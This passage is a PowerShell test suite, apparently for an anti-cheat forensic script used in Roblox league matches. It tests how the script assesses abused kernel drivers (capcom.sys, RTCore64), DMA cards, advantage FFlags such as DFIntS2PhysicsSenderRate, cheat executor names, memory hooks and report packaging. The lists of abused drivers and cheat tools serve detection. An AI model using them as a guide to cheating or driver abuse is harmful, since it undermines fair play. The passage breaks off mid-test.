function New-EvRec([int]$id, [hashtable]$fields, [datetime]$at, [long]$rid = 1, [string]$log = 'System') { return [PSCustomObject]@{ EventId = $id; Id = $id; Fields = $fields; Time = $at; RecordId = $rid; LogName = $log; Detail = ''; Xml = ''; Positional = @() } }
$script:m0 = (Get-Date).AddMinutes(-60); $script:m1 = (Get-Date).AddMinutes(-20); $script:mIn = (Get-Date).AddMinutes(-40)      # a made-up match and a time inside it

T executed drivers 'an ordinary hardware tool''s signed driver is no flag; the same name unsigned or in a user folder is a lead' {
    $ok = Get-DriverAssessment (New-Drv) @() $null $null; $un = Get-DriverAssessment (New-Drv @{ Signed = 'NotSigned' }) @() $null $null; $usr = Get-DriverAssessment (New-Drv @{ Path = 'C:\Users\a\Downloads\RTCore64.sys' }) @() $null $null
    $noOwner = Get-DriverAssessment (New-Drv @{ Name = 'capcom'; ImageLeaf = 'capcom.sys'; Path = 'C:\Windows\System32\drivers\capcom.sys'; SoftwareText = '' }) @() $null $null
    $null -eq $ok.Class -and $un.Class -eq 'Investigative Lead' -and $usr.Class -eq 'Investigative Lead' -and $noOwner.Class -eq 'Investigative Lead' }
T executed drivers 'a listed driver is found by the name of its file too, whatever the service is called' { (Get-DriverAssessment (New-Drv @{ Name = 'updater'; ImageLeaf = 'capcom.sys'; Path = 'C:\Windows\System32\drivers\capcom.sys'; SoftwareText = '' }) @() $null $null).Class -eq 'Investigative Lead' }
T executed drivers 'a driver service that came and went during the match counts more than one from before the script started' {
    $h = @{ Name = 'mapper'; ImageLeaf = 'mapper.sys'; Path = 'C:\x\mapper.sys'; FileExists = $false; Signed = ''; Publisher = ''; Loaded = $false; SoftwareText = ''; GoneEvent = 'log System event 7045 record 5' }
    $h.GoneWhen = 'match'; $a = Get-DriverAssessment (New-Drv $h) @(New-Fact 'EventLog:SCM' $script:mIn) $script:m0 $script:m1; $h.GoneWhen = 'session'; $b = Get-DriverAssessment (New-Drv $h) @(New-Fact 'EventLog:SCM' (Get-Date)) $script:m0 $script:m1
    $h.GoneWhen = 'earlier'; $c = Get-DriverAssessment (New-Drv $h) @(New-Fact 'EventLog:SCM' $script:m0.AddDays(-3)) $script:m0 $script:m1; $a.Class -eq 'Possible Kernel Cheat' -and $b.Class -eq 'Investigative Lead' -and $null -eq $c.Class }
T executed drivers 'Defender naming a listed driver is the same reason again, not a second one' {
    $h = @{ Name = 'capcom'; ImageLeaf = 'capcom.sys'; Path = 'C:\Windows\System32\drivers\capcom.sys'; SoftwareText = ''; DefenderEvent = 'log D event 1116 record 1' }; $f = @((New-Fact 'ServiceRegistration'), (New-Fact 'LoadedState' (Get-Date)), (New-Fact 'FileOnDisk'), (New-Fact 'EventLog:Defender' $script:mIn))
    $one = Get-DriverAssessment (New-Drv $h) $f $script:m0 $script:m1; $h.GoneEvent = 'log System event 7045 record 5'; $h.GoneWhen = 'match'; $two = Get-DriverAssessment (New-Drv $h) @($f + (New-Fact 'EventLog:SCM' $script:mIn)) $script:m0 $script:m1
    $one.Class -eq 'Possible Kernel Cheat' -and $two.Class -eq 'Detected Kernel Cheat' }
T executed drivers 'a Windows record belongs to a driver only when it names exactly that file or service' {
    $r1 = New-EvRec 3077 @{ 'File Name' = '\Device\HarddiskVolume3\Windows\System32\drivers\myrtcore64.sys' } (Get-Date) 1; $r2 = New-EvRec 3077 @{ 'File Name' = '\Device\HarddiskVolume3\Tools\RTCore64.sys' } (Get-Date) 2; $r3 = New-EvRec 4697 @{ ServiceName = 'RTCore64' } (Get-Date) 3 'Security'
    $ix = Get-DriverIndex @($r1, $r2, $r3); $got = @(Get-DriverRecords $ix 'RTCore64' '' 'rtcore64.sys' | ForEach-Object { $_.RecordId } | Sort-Object); ($got -join ',') -eq '2,3' }
T executed drivers 'two different installed programs cannot add up to the owner of a driver' {
    $two = Get-AbusedOwner 'iqvw64e' 'Intel Graphics Driver Intel C:\a ; Realtek Ethernet Controller Realtek C:\b ; '; $one = Get-AbusedOwner 'iqvw64e' 'Intel Network Connections Intel C:\a ; '; $two.Known -and -not $two.Found -and $one.Found -and (Get-ExplainedDrivers 'Genshin Impact COGNOSPHERE C:\g ; ') -contains 'mhyprot2' -and (Get-ExplainedDrivers '') -notcontains 'mhyprot2' }
T executed drivers 'drivers for hardware this PC does not have are one line, not one line each' {
    $reg = @(1..5 | ForEach-Object { [PSCustomObject]@{ Name = "disk$_"; Path = "C:\Windows\System32\drivers\disk$_.sys"; FileExists = $true; Start = 0 } }); $d = @(Get-DriverDiff @() $reg @()); $d.Count -eq 1 -and $d[0].Kind -eq 'BootNotLoaded' -and $d[0].Name -eq '5 driver(s)' }
T executed drivers 'install records are matched to the service that is there now, also when Windows wrote its shown name' {
    $global:MatchStart = $script:m0; $global:MatchEnd = $script:m1; $global:SessionStart = (Get-Date).AddHours(-2); function Set-LogSource {}; function Get-SigInfo { [PSCustomObject]@{ Status = 'Missing'; Cn = '' } }
    function Get-EventLogRecordsByKey($k) { if ($k -ne 'SCM') { return }; New-EvRec 7045 @{ ServiceName = 'NVIDIA Display Driver'; ImagePath = '\SystemRoot\System32\DriverStore\FileRepository\nv\nvlddmkm.sys'; ServiceType = 'kernel mode driver' } $script:mIn 1; New-EvRec 7045 @{ ServiceName = 'qwx'; ImagePath = 'C:\Users\a\AppData\Local\Temp\qwx.sys'; ServiceType = 'text in another language' } $script:mIn 2 }
    $global:ReportData = @{ Sources = @{}; Hardware = @(); Skipped = @{} }
    $inv = [PSCustomObject]@{ Registered = @([PSCustomObject]@{ Name = 'nvlddmkm'; Display = '@oem5.inf,%x%;NVIDIA Display Driver'; ImagePath = 'x'; Path = 'C:\Windows\System32\DriverStore\FileRepository\nv\nvlddmkm.sys'; Start = 3; FileExists = $true; Signed = 'Valid'; Publisher = 'NVIDIA Corporation'; Sha256 = ''; Version = ''; Modified = $null; Loaded = $true }); Loaded = @([PSCustomObject]@{ Name = 'nvlddmkm'; Path = '' }); Installed = @(); Store = @() }
    Invoke-Drivers $inv '' 14; $f = @($global:Flags); $f.Count -eq 1 -and $f[0].Subject -eq 'qwx' -and $f[0].Class -eq 'Possible Kernel Cheat' }

T executed logsource 'a log that Windows ships switched off is only noted; an ordinary log that cannot be read is a gap' {
    function Get-LogAccess { [PSCustomObject]@{ State = 'Disabled'; Detail = 'log is switched off on this PC'; Count = 0; Days = 0; Truncated = $false; Log = 'x' } }
    Set-LogSource 'Microsoft-Windows-DriverFrameworks-UserMode/Operational' 0 14; $a = Outcome; Set-LogSource 'System' 0 14; $a -eq 'CLEAN' -and (Outcome) -eq 'INCOMPLETE' }
T executed logsource 'reaching the record limit is a gap only when records from this session may be missing' {
    function New-Rec($pe) { [PSCustomObject]@{ Time = $pe.Time } }; function Add-RecordOnce {}; function Get-FileRef {}; $global:EventRecords = @(); $global:ReadStat = @{ 'System|7045' = @{ Truncated = $true } }
    function Get-Parsed { New-EvRec 7045 @{} $global:SessionStart.AddDays(-2) }; [void]@(Get-EventLogRecordsByKey 'SCM' 'System' @(7045) 14 1); $a = Outcome
    function Get-Parsed { New-EvRec 7045 @{} $global:SessionStart.AddMinutes(5) }; [void]@(Get-EventLogRecordsByKey 'SCM' 'System' @(7045) 14 1); $a -eq 'CLEAN' -and (Outcome) -eq 'INCOMPLETE' }

T executed hardware 'a PCI part without a driver is common; it is a lead only when it appeared during the match' {
    $d = [PSCustomObject]@{ InstanceId = 'PCI\VEN_1022&DEV_1649&SUBSYS_16491022&REV_00\4&1&0&0'; Name = 'PCI Encryption/Decryption Controller'; Class = ''; Status = 'Error'; Problem = 28; Manufacturer = '' }
    $a = Get-DmaAssessment $d @(New-Fact 'DeviceProperties' $script:m0.AddDays(-30)) $script:m0 $script:m1; $b = Get-DmaAssessment $d @(New-Fact 'DeviceProperties' $script:mIn) $script:m0 $script:m1; $null -eq $a.Class -and $b.Class -eq 'Investigative Lead' }
T executed hardware 'the name of the chip maker does not explain a DMA card; the signed driver of a capture card does' {
    $x = [PSCustomObject]@{ Name = 'Memory Controller'; Manufacturer = 'Xilinx Corporation' }; $s = [PSCustomObject]@{ Provider = 'Xilinx'; InfName = ''; Description = ''; Signed = 'Valid' }; $m = [PSCustomObject]@{ Provider = 'Magewell Electronics'; InfName = ''; Description = ''; Signed = 'Valid' }
    -not (Get-DeviceExplanation $x $s).Explained -and (Get-DeviceExplanation $x $m).Explained }
T executed hardware 'the Windows setup log: installs and removals are told apart and the driver package is read' {
    $r = @(ConvertFrom-SetupApiLog @('>>>  [Device Install (Hardware initiated) - USB\VID_0403&PID_601F\1]', '>>>  Section start 2026/12/20 10:00:00.123', '     dvi:      Driver INF    - oem42.inf (C:\WINDOWS\x\oem42.inf)', '<<<  [Exit status: SUCCESS]', '>>>  [Delete Device - USB\VID_0403&PID_601F\1]', '>>>  Section start 2026/12/20 11:00:00.123', '<<<  [Exit status: SUCCESS]'))
    $r.Count -eq 2 -and $r[0].Kind -eq 'Device Install (Hardware initiated)' -and $r[0].Inf -eq 'oem42.inf' -and $r[1].Kind -eq 'Delete Device' -and $r[1].Time.Hour -eq 11 }

T executed fflags 'flags that Roblox itself allows are no finding, and parts of other words do not count as an advantage flag' {
    $c = { param($n) Get-FFlagCategory $n }
    (& $c 'DFIntCSGLevelOfDetailSwitchingDistance') -eq 'Performance' -and (& $c 'FFlagDebugSkyGray') -eq 'Performance' -and (& $c 'FFlagLuaMappingCache') -eq 'Unknown' -and (& $c 'FFlagDnsResolverFix') -eq 'Unknown' -and (& $c 'DFIntS2PhysicsSenderRate') -eq 'NetworkPhysics' -and (& $c 'DFIntUserPingLimit') -eq 'NetworkPhysics' }
T executed fflags 'a flag name in a Roblox log counts only when it is written out in full' {
    (Test-WholeName 'set DFIntS2PhysicsSenderRate = 1' 'DFIntS2PhysicsSenderRate') -and -not (Test-WholeName 'DFIntS2PhysicsSenderRateMax=1 XDFIntS2PhysicsSenderRate' 'DFIntS2PhysicsSenderRate') -and -not (Test-WholeName '' 'x') }
T executed fflags 'the game''s own experiment file: normal entries are nothing, added plain flags are found, a new form is not blamed on the player' {
    $good = '{"FFlagA_IXPValue":"false;1;2;3;4;flagbank","DFIntB_IXPValue":"7;1;2;3;4;dev_controlled"}'; $a = ConvertFrom-ExperimentFile $good; $b = ConvertFrom-ExperimentFile ($good.TrimEnd('}') + ',"DFIntS2PhysicsSenderRate":"1"}')
    $c = ConvertFrom-ExperimentFile ('{' + ((1..150 | ForEach-Object { '"FFlagNew{0}":"true"' -f $_ }) -join ',') + '}')
    $a.Normal -eq 2 -and $a.Parsed.Empty -and $b.Parsed.Flags.Count -eq 1 -and $b.Parsed.Flags[0].Category -eq 'NetworkPhysics' -and $c.NewForm -and $c.Parsed.Flags.Count -eq 0 }
function New-FlagFolder([string]$name, [hashtable]$files) {
    $r = Join-Path $sandbox $name; foreach ($k in $files.Keys) { $p = Join-Path $r $k; New-Item -ItemType Directory (Split-Path $p) -Force | Out-Null; [IO.File]::WriteAllText($p, $files[$k]) }; return $r
}
$script:ixp = '{"FFlagA_IXPValue":"false;1;2;3;4;flagbank"}'
T executed fflags 'the settings files that every PC with Roblox has raise no flag' {
    $script:rbx = New-FlagFolder 'ff1' @{ 'ClientSettings\IxpSettings.json' = $script:ixp; 'ClientSettings\StudioIxpSettings.json' = $script:ixp; 'ClientSettings\StudioAppSettings.json' = '{"DFIntS2PhysicsSenderRate":"15"}'; 'Versions\v1\RobloxPlayerBeta.exe' = 'x'; 'Versions\v2\RobloxStudioBeta.exe' = 'x'; 'Versions\v2\ClientSettings\ClientAppSettings.json' = '{"DFIntS2PhysicsSenderRate":"15"}' }
    function Get-RobloxInstallFolders { $script:rbx }; function Get-LauncherLayout { @() }; $keep = $env:LOCALAPPDATA; $env:LOCALAPPDATA = Join-Path $sandbox 'emptyla'; $global:ReportData = @{ Sources = @{}; FFlags = @() }; $global:EvidenceData = @{ LogEvidence = @() }
    try { Invoke-FFlags } finally { $env:LOCALAPPDATA = $keep }; @($global:Flags).Count -eq 0 -and @($global:ReportData.FFlags).Count -eq 4 -and (Outcome) -eq 'CLEAN' }
T executed fflags 'an advantage flag in the game''s override file, and an experiment file that was locked, are found' {
    $script:rbx = New-FlagFolder 'ff2' @{ 'ClientSettings\IxpSettings.json' = $script:ixp; 'Versions\v1\RobloxPlayerBeta.exe' = 'x'; 'Versions\v1\ClientSettings\ClientAppSettings.json' = '{"DFIntS2PhysicsSenderRate":"1","FFlagDebugSkyGray":"true"}' }
    $lock = Join-Path $script:rbx 'ClientSettings\IxpSettings.json'; [IO.File]::SetAttributes($lock, 'ReadOnly'); function Get-RobloxInstallFolders { $script:rbx }; function Get-LauncherLayout { @() }; $keep = $env:LOCALAPPDATA; $env:LOCALAPPDATA = Join-Path $sandbox 'emptyla'; $global:ReportData = @{ Sources = @{}; FFlags = @() }; $global:EvidenceData = @{ LogEvidence = @() }
    try { Invoke-FFlags } finally { $env:LOCALAPPDATA = $keep; [IO.File]::SetAttributes($lock, 'Normal') }
    $c = @($global:Flags | ForEach-Object { $_.Class } | Sort-Object); $c.Count -eq 2 -and $c[0] -eq 'Investigative Lead' -and $c[1] -eq 'Possible FFlag Exploit' -and (@($global:Flags | ForEach-Object { $_.Why }) -join ' ') -match 'read-only' }

T executed sharing 'Windows'' own driver is not USB sharing; real USB sharing is; a remote-control program''s USB driver is only listed' {
    $null -eq (Get-SharingRelevance 'mausbip C:\Windows\System32\drivers\mausbip.sys') -and (Get-SharingRelevance 'usbip_vhci x ; ') -and (Get-SharingRelevance 'VirtualHere Client ; ') -and $null -eq (Get-SharingRelevance 'Parsec Virtual USB Adapter Driver ; ') -and (Get-SharingRelevance 'Parsec Virtual USB Adapter Driver ; ' -Minor) }
T executed sharing 'the list of typed commands keeps only entries that matter' {
    $null -eq (Get-RunRelevance 'powershell') -and $null -eq (Get-RunRelevance 'cmd') -and (Get-RunRelevance 'powershell -nop -c x') -and (Get-RunRelevance 'pnputil /add-driver a.inf') -and $null -eq (Get-RunRelevance 'C:\Program Files\Admaster\admaster.exe') -and (Get-RunRelevance 'C:\Users\a\Downloads\thing.exe') }

function Reset-Hist { $h = $global:Hist; $h.Items.Clear(); $h.Sources.Clear(); $h.Seq = 0; $h.Dropped = 0; $h.TimedOut = $false; $h.Partial = ''; $h.Start = (Get-Date).AddDays(-30); $global:HistDeadline = (Get-Date).AddMinutes(4) }
T executed history 'the two records that Windows writes about one crash count as one shutdown' {
    Reset-Hist; $n = (Get-Date).AddDays(-2); function Get-HistEvents($log, $ids) { [PSCustomObject]@{ Records = $(if ($ids -contains 6008) { @((New-EvRec 41 @{} $n 1), (New-EvRec 6008 @{} $n.AddSeconds(20) 2), (New-EvRec 6005 @{} $n.AddSeconds(20) 3), (New-EvRec 41 @{} $n.AddHours(5) 4)) } else { @() }); Status = 'readable'; Truncated = $false; Max = 400 } }
    Get-HistSystem; $s = @($global:Hist.Sources | Where-Object { $_.Name -like 'Restarts*' })[0].Detail; @($global:Hist.Items | Where-Object { $_.What -match 'shut down unexpectedly' }).Count -eq 2 -and $s -match 'started 1 time' -and $s -match 'unexpectedly 2 time' }
T executed history 'the same refused file is one line with a count, and the newest records are kept' {
    $s = Select-Newest @(1..9 | ForEach-Object { [PSCustomObject]@{ Time = (Get-Date).AddMinutes($_); N = $_ } }) 3; Reset-Hist; $n = (Get-Date).AddDays(-1); function ConvertTo-DosPath($p) { 'C:' + ($p -replace '^\\Device\\HarddiskVolume\d+', '') }
    function Get-HistEvents { $r = @(1..5 | ForEach-Object { $e = New-EvRec 3033 @{} $n.AddMinutes($_) $_; $e.Xml = '<Data>\Device\HarddiskVolume3\t\a.dll</Data>'; $e }); [PSCustomObject]@{ Records = $r; Status = 'readable'; Truncated = $false; Max = 600 } }
    Get-HistCodeIntegrity; ($s.Items.N -join ',') -eq '7,8,9' -and $s.Text -match 'newest 3' -and $global:Hist.Items.Count -eq 1 -and $global:Hist.Items[0].What -match '5 such records' -and $global:Hist.Items[0].Path -eq 'C:\t\a.dll' }
T executed history 'the look back over 30 days does not change what is said about the logs of this session' {
    $global:EventCache = @{}; $global:LogStatus = @{}; $global:ReadStat = @{}; $global:HistLogStatus = $null; function Set-LogAccess {}; function Get-LogAccess {}; function Get-WinEvent { param($ListLog, $FilterHashtable, $MaxEvents) if ($ListLog) { return [PSCustomObject]@{ IsEnabled = $true } }; @(1..$MaxEvents | ForEach-Object { [PSCustomObject]@{ Id = 1 } }) }
    [void]@(Get-EventLogRecords 'System' @(1) 14 50); [void]@(Get-EventLogRecords 'System' @(1) 30 5 $null 'history|'); $global:ReadStat['System|1'].Read -eq 50 -and $global:HistReadStat['System|1'].Read -eq 5 }
T executed history 'a look back that ran out of time is a gap' {
    Reset-Hist; $global:StepName = 'Historical investigation'; foreach ($f in 'Get-HistCleared', 'Get-HistDefender', 'Get-HistCodeIntegrity', 'Get-HistSystem', 'Get-HistProcessStarts', 'Get-HistPrefetch', 'Get-HistRobloxLogs', 'Get-HistOtherRecords') { Set-Item "function:local:$f" { } }
    $global:EventCache = @{}; $global:EventParsedCache = @{}; function Get-HistLogs { $global:Hist.TimedOut = $true }; Invoke-HistoryInvestigation -Force; $p = $global:Hist.Partial; if ($p) { Remove-Item -LiteralPath $p -ErrorAction SilentlyContinue }; $global:Hist.Partial = ''
    -not $global:Hist.Complete -and (Outcome) -eq 'INCOMPLETE' }

function Use-Signals { $global:Signals = @($global:SeedSignals | ForEach-Object { ConvertTo-Signal $_ 'built-in' } | Where-Object { $_ }); $global:AccessData = @{ Signals = @(); Hooks = @(); Regions = @(); Digests = @(); Dossiers = @(); NotRun = @(); Modules = @() }; $global:EvidenceData = @{ Modifications = @() } }
T executed signals 'names of cheats, ordinary tools and ordinary words are told apart' {
    Use-Signals; $k = { param($t, $w = 'process') (@(Find-Signals $t $w) | ForEach-Object { $_.Strength }) -join ',' }
    $global:Signals.Count -eq @($global:SeedSignals).Count -and (& $k 'solara.exe') -eq 'strong' -and (& $k 'AutoHotkey64.exe') -eq 'tool' -and (& $k 'Delta X.zip' 'file') -eq 'word' -and (& $k 'wavebrowser.exe') -eq '' -and (& $k 'notes.lua' 'file') -eq 'word' -and (& $k 'silent aim v2.exe') -eq 'strong' }
T executed signals 'files that only lie in a folder share one lead; a running program gets its own; ordinary words and tools are only listed' {
    Use-Signals; function Get-SubjectSources { @('name') }; function Get-StableFileIdentity { [PSCustomObject]@{ Stable = $false; Note = 'n' } }; function Get-SigInfo($p) { [PSCustomObject]@{ Status = $(if ($p -match 'signed') { 'Valid' } else { 'NotSigned' }); Cn = 'Some Maker' } }
    $c = { param($kind, $st, $path) [PSCustomObject]@{ Category = 'Executor'; Signal = 's'; Note = 'n'; Strength = $st; Kind = $kind; Name = ($path -split '\\')[-1]; Path = $path; Proc = $null; Pid = 0; Modified = $(if ($kind -eq 'file') { Get-Date } else { $null }) } }
    Add-SignalFlags @((& $c 'file' 'strong' 'C:\d\solara.zip'), (& $c 'file' 'strong' 'C:\d\krnl.zip'), (& $c 'file' 'tool' 'C:\d\ahk.exe'), (& $c 'file' 'word' 'C:\d\a.lua'), (& $c 'process' 'word' 'C:\signed\delta x.exe'), (& $c 'process' 'strong' 'C:\e\solara.exe'))
    @($global:Flags).Count -eq 2 -and @($global:Flags | Where-Object { $_.Class -ne 'Investigative Lead' }).Count -eq 0 -and @($global:Flags | Where-Object { $_.Subject -like 'files and installed programs*' -and $_.Needles.Count -eq 2 }).Count -eq 1 -and @($global:AccessData.Signals).Count -eq 6 }
T executed signals 'a signature counts only together with the right maker for that kind of program' {
    $s = { param($cn) [PSCustomObject]@{ Status = 'Valid'; Cn = $cn } }; $p = 'C:\Program Files\obs-studio\bin\64bit\obs64.exe'
    (Get-LegitContext 'obs64.exe' $p (& $s 'Open Source Developer, Hugh Bailey')).Legit -and -not (Get-LegitContext 'obs64.exe' $p (& $s 'Some Other Ltd')).Legit -and -not (Get-LegitContext 'obs64.exe' $p ([PSCustomObject]@{ Status = 'NotSigned'; Cn = '' })).Legit -and -not (Get-LegitContext 'x.exe' 'C:\x.exe' (& $s 'Fake Microsoft Tools')).Legit }
T executed signals 'an outside pattern that is too slow is switched off and the report says so; a built-in one never is' {
    Use-Signals; $global:Signals = @((ConvertTo-Signal ([PSCustomObject]@{ Id = 'slow'; Category = 'Executor'; Rx = '^(a+)+$' }) 'signal file')); $t = ('a' * 40) + '!'; foreach ($i in 1..4) { [void]@(Find-Signals $t 'process') }
    $global:Signals[0].Off -and [string]$global:Collectors['Signal scan'].State -eq 'Partially Completed' }
T executed signals 'when the check of the evidence itself fails, no flag keeps the strongest class and the run is incomplete' {
    Use-Signals; $global:AccessRan = $false; $global:Warnings = @(); $global:Snaps = @{}; foreach ($f in 'Initialize-Signals', 'Invoke-MemoryInvestigation', 'Add-MemoryFlags', 'Add-AccessFlags', 'Invoke-SignalScan', 'Add-SignalFlags', 'Add-GapFlags', 'Invoke-FlagReliability') { Set-Item "function:local:$f" { } }; function Invoke-Reliability { throw 'boom' }
    [void](Add-Flag @{ Domain = 'Driver'; Subject = 'x'; Class = 'Detected Kernel Cheat'; Headline = 'h'; Explanation = 'e'; Why = 'w'; Related = 'r'; Refs = @(); Confidence = 'High'; Verification = 'v'; Sources = @('a', 'b', 'c'); Needles = @(); When = (Get-Date) })
    Invoke-AccessInvestigation; $global:Flags[0].Class -eq 'Possible Kernel Cheat' -and $global:Findings[0].Title -like 'Possible Kernel Cheat*' -and $global:Findings[0].Area -eq 'V12 Possible' -and (Outcome) -eq 'INCOMPLETE' }
T executed signals 'changed code in the game: a shorter reading is not compared, a known program is only noted, an unexpected target counts' {
    function Get-SnapIdentity { [PSCustomObject]@{ State = 'IdentityConfirmed'; Why = 'same' } }; function Get-ModuleAssessment {}; function Get-RegionAssessment {}; function Get-SnapDuring { $true }; function Get-SubjectSources {}; function Get-HookAssessment($row) { [PSCustomObject]@{ Flag = $row.Bad; Direct = $row.Bad; Marker = $false; Verdict = 'v'; Owner = $row.Own; OwnerPath = ''; Why = 'w' } }
    function Get-AllHookRows($s) { @($s.Rows) }; $dg = { param($r, $b) [PSCustomObject]@{ Module = 'ntdll.dll'; Remote = ($r * 20); Local = 'l'; SameBase = $true; Bytes = $b } }; $row = { param($bad, $own) [PSCustomObject]@{ Module = 'ntdll.dll'; Function = 'NtX'; RemoteHex = 'E9'; LocalHex = '4C'; Bad = $bad; Own = $own } }
    $mk = { param($base, $d, $rows) [PSCustomObject]@{ Pid = 7; Label = $(if ($base) { 'start' } else { 'end' }); Taken = $(if ($base) { $script:m0 } else { $script:mIn }); ProcStart = $script:m0; IsBaseline = $base; Regions = $null; Mods = @(); Hooks = [PSCustomObject]@{ Ok = $true; Err = '' }; HooksEx = $null; Digests = @($d); Rows = @($rows) } }
    $run = { param($d, $rows) Reset-State; Use-Signals; $b = & $mk $true (& $dg 'a' 100) @(); $global:MemBase = @{ k = $b }; $global:Snaps = @{ b = $b; e = (& $mk $false $d $rows) }; Add-MemoryFlags | Out-Null; (@($global:Flags | Where-Object { $_.Domain -eq 'V121-Memory' } | ForEach-Object { $_.Class }) -join ',') }
    $short = & $run (& $dg 'b' 60) @(); $known = & $run (& $dg 'b' 100) @(& $row $false 'overlay.dll'); $odd = & $run (& $dg 'b' 100) @(& $row $true 'zz.dll'); $none = & $run (& $dg 'b' 100) @(); $same = & $run (& $dg 'a' 100) @()
    $short -eq '' -and $known -eq '' -and $odd -eq 'Possible Memory Manipulation' -and $none -eq 'Investigative Lead' -and $same -eq '' }

T executed reports 'START HERE puts a detected cheat first, then possible ones, and never under background' {
    $global:Meta = @{ 'F-0001' = [PSCustomObject]@{ Class = 'Possible DMA' }; 'F-0002' = [PSCustomObject]@{ Class = 'Detected DMA' }; 'F-0003' = [PSCustomObject]@{ Class = 'Investigative Lead' } }
    $rows = @('F-0001', 'F-0002', 'F-0003' | ForEach-Object { [PSCustomObject]@{ F = [PSCustomObject]@{ Id = $_; Kind = 'CHECK'; Title = "title $_"; Area = 'a' }; I = [PSCustomObject]@{ Pri = 2 }; Class = 'Investigative lead' } })
    $t = @(Get-FlagsStartHere $rows) -join "`n"; $t -match 'Look at first: 2 flag' -and $t.IndexOf('flag 2: Detected DMA') -gt 0 -and $t.IndexOf('flag 2: Detected DMA') -lt $t.IndexOf('flag 1: Possible DMA') -and $t -match 'Staff review: 1 lead' -and $t -match 'Background only: 0' }
T executed reports 'repeated observations are counted once, however often the report asks' {
    function Get-DupKey { 'same' }; $rows = @(1..3 | ForEach-Object { [PSCustomObject]@{ F = [PSCustomObject]@{ Id = "F-000$_"; Time = (Get-Date).AddSeconds($_) } } }); [void](Get-DuplicateMap $rows); [void](Get-DuplicateMap $rows); @($global:DupCount['F-0001']).Count -eq 2 }
T static reports 'the machine-readable flag list is a list also when there is only one flag' { $source -match 'ConvertTo-Json -InputObject @\(\$js\)' }

# ---- V12.3.5: evidence, reports and the package ----
foreach ($n in '$global:UsnLineRx', '$global:ExpectedProvider', '$global:EvidenceStatuses') { Import-Assignment $n }
$script:guardText = @($funcAsts | Where-Object { $_.Name -eq 'Start-SessionGuard' })[0].Extent.Text
T static desktops 'the live guard counts desktops with the same code as the rest of the script' { $script:guardText -match 'Get-VDeskListCount' -and $script:guardText -notmatch 'VirtualDesktopIDs' }
T executed desktops 'more windows than the desktop list explains means not known, and one desktop without a list is one' {
    function Get-VDeskListCount { 1 }; $global:NativeOk = $false; $one = Get-VirtualDesktopCount; function Get-VDeskListCount { 3 }; $three = Get-VirtualDesktopCount; function Get-VDeskListCount { 0 }; $none = Get-VirtualDesktopCount
    $one -eq 1 -and $three -eq 3 -and $null -eq $none -and $global:VDeskWhy }

T executed rules 'a league rule that was never measured makes the run INCOMPLETE; a measured break of it does not count as a gap' {
    $global:MatchStart = (Get-Date).AddMinutes(-5); $global:MatchEnd = Get-Date; $global:RuleChecked = @{}; foreach ($k in $global:RuleDefs.Keys) { $global:RuleChecked[$k] = $true }
    $all = Outcome; $global:RuleChecked.Remove('Desktop'); $gap = Outcome; Add-Finding 'RULE' 'Desktop' 'two desktops' 'd'; $rows = @(Get-UnmeasuredRuleRows).Count; $broken = Outcome
    $all -eq 'CLEAN' -and $gap -eq 'INCOMPLETE' -and $rows -eq 0 -and $broken -eq 'RULE BROKEN' }
T executed rules 'Tier 1 is not marked down for the allowed-programs rule, which it does not have' {
    $global:MatchEnd = Get-Date; $global:FullChecks = $false; $global:RuleChecked = @{}; foreach ($k in $global:RuleDefs.Keys) { if ($k -ne 'AllowedPrograms') { $global:RuleChecked[$k] = $true } }; @(Get-UnmeasuredRuleRows).Count -eq 0 }

T executed zipfile 'a zip that another program holds for a moment is packed and read again, and a missing one is reported at once' {
    $z = Join-Path $sandbox 'held.zip'; $d = Join-Path $sandbox 'held'; New-Item -ItemType Directory $d -Force | Out-Null; Set-Content (Join-Path $d 'a.txt') 'one'; Add-FilesToZip $z $d (Get-ChildItem $d -File)
    $script:lock = [IO.File]::Open($z, 'Open', 'Read', 'None'); $script:waits = 0; function Start-Sleep { $script:waits++; if ($script:waits -eq 2 -and $script:lock) { $script:lock.Dispose(); $script:lock = $null } }
    try { $h = Get-ZipEntryHashes $z } finally { if ($script:lock) { $script:lock.Dispose() } }
    $n = $script:waits; $gone = Get-ZipEntryHashes (Join-Path $sandbox 'nothere.zip'); $n -eq 2 -and $h.Count -eq 1 -and $h['a.txt'] -eq (Get-FileSha (Join-Path $d 'a.txt')) -and $null -eq $gone -and $script:waits -eq 2 }
T executed zipfile 'one file that cannot be read is named and does not stop the others' {
    $d = Join-Path $sandbox 'onebad'; New-Item -ItemType Directory $d -Force | Out-Null; foreach ($i in 1..4) { Set-Content (Join-Path $d "f$i.txt") "text $i" }; $z = Join-Path $sandbox 'onebad.zip'; $l = [IO.File]::Open((Join-Path $d 'f2.txt'), 'Open', 'Read', 'None')
    try { Add-FilesToZip $z $d (Get-ChildItem $d -File) } finally { $l.Dispose() }
    $h = Get-ZipEntryHashes $z; $h.Count -eq 3 -and -not $h.ContainsKey('f2.txt') -and (Outcome) -eq 'INCOMPLETE' -and [string]$global:Collectors['Package step: files for the package'].Detail -match 'f2\.txt' }
T executed zipfile 'a folder given by its short 8.3 name gives the same names inside the zip' {
    $d = Join-Path $sandbox 'a folder with a long name'; New-Item -ItemType Directory (Join-Path $d 'sub') -Force | Out-Null; Set-Content (Join-Path $d 'sub\a.txt') 'x'
    $s = $d; try { $s = (New-Object -ComObject Scripting.FileSystemObject).GetFolder($d).ShortPath } catch {}
    $z = Join-Path $sandbox 'short.zip'; Add-FilesToZip $z $s (Get-ChildItem -LiteralPath $d -File -Recurse); (@((Get-ZipEntryHashes $z).Keys) -join '|') -eq 'sub/a.txt' }

T executed copies 'hidden files and names that are too long are kept in the copy of a folder' {
    $src = Join-Path $sandbox 'cpsrc'; New-Item -ItemType Directory (Join-Path $src 'in') -Force | Out-Null; Set-Content (Join-Path $src 'a.txt') 'a'; Set-Content (Join-Path $src 'in\h.txt') 'h'; (Get-Item (Join-Path $src 'in\h.txt')).Attributes = 'Hidden'
    $long = ('n' * 200) + '.lnk'; [IO.File]::WriteAllText($(if ($env:OS) { '\\?\' } else { '' }) + (Join-Path $src $long), 'long'); $dest = Join-Path $sandbox 'cpout'; $r = Copy-ArtifactDir 'Test' $src $dest
    $got = @(Get-ChildItem -LiteralPath $dest -Recurse -File -Force | ForEach-Object { $_.Name })
    $r -match '^OK' -and $got -contains 'a.txt' -and $got -contains 'h.txt' -and (Get-Content -LiteralPath (Join-Path $dest 'LONG-NAMES.txt') -Raw) -match [regex]::Escape($long) -and @($got | Where-Object { $_ -like 'LONG-NAME-001*' }).Count -eq 1 -and (Outcome) -eq 'CLEAN' }
T executed copies 'a file that cannot be copied is named and makes the copy partial' {
